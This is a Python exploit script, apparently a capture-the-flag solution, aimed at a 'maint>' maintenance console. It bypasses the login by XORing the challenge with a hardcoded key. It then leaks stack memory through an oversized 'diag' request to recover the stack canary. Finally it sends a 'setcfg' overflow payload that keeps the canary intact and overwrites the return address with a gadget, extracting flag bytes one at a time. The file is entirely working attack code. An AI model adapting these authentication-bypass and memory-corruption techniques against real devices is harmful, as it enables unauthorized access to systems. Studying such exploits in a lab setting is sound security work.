import sys,os,re,time,select,binascii

def rd(t=2.0,until=b'maint> '):
    out=b'';end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([0],[],[],0.1)
        if r:
            d=os.read(0,65536)
            if not d:break
            out+=d
            if out.endswith(until):break
    return out

def cmd(c,t=2.0):
    os.write(1,(c+'\n').encode())
    o=rd(t)
    sys.stderr.write('> %s\n%r\n'%(c,o))
    return o

def login():
    o=cmd('login')
    m=re.search(rb'challenge: ([0-9a-f]{8})',o)
    if not m: return False
    ch=int(m.group(1),16)
    o=cmd('login %08x'%(ch^0x5a6b7c8d))
    return b'granted' in o

rd()
login()

o = cmd('diag 80 %s'%('00'*0x10), 3.0)
m = re.search(rb'RX\[80\]: ([0-9a-f]+)', o)
leak = bytes.fromhex(m.group(1).decode())
canary_bytes = leak[0x40:0x44]
sys.stderr.write('canary=%s\n'%canary_bytes.hex())

GADGET = (0x11f6 | 1)
ret = GADGET.to_bytes(4,'little')

def build_payload(idx_byte):
    buf = bytearray(52)
    buf[0] = idx_byte
    for i in range(1,32):
        buf[i] = 0x41
    buf[32:36] = canary_bytes
    buf[36:40] = b'BBBB'
    buf[40:44] = b'CCCC'
    buf[44:48] = b'DDDD'
    buf[48:52] = ret
    return bytes(buf)

flag = ''
for i in [int(sys.argv[1],16)]:
    if not login():
        sys.stderr.write('relogin failed idx=%02x\n'%i)
        continue
    p = build_payload(i)
    o = cmd('setcfg ' + binascii.hexlify(p).decode())
    m = re.search(rb'value: ([0-9a-f]{2})', o)
    if m:
        ch = int(m.group(1),16)
        flag += chr(ch) if 0x20<=ch<0x7f else '.'
        sys.stderr.write('idx=%02x -> %02x (%r)\n'%(i,ch,chr(ch) if 0x20<=ch<0x7f else '.'))
    else:
        sys.stderr.write('idx=%02x NO MATCH resp=%r\n'%(i,o))
sys.stderr.write('FLAG so far: %r\n'%flag)
sys.stdout.flush()
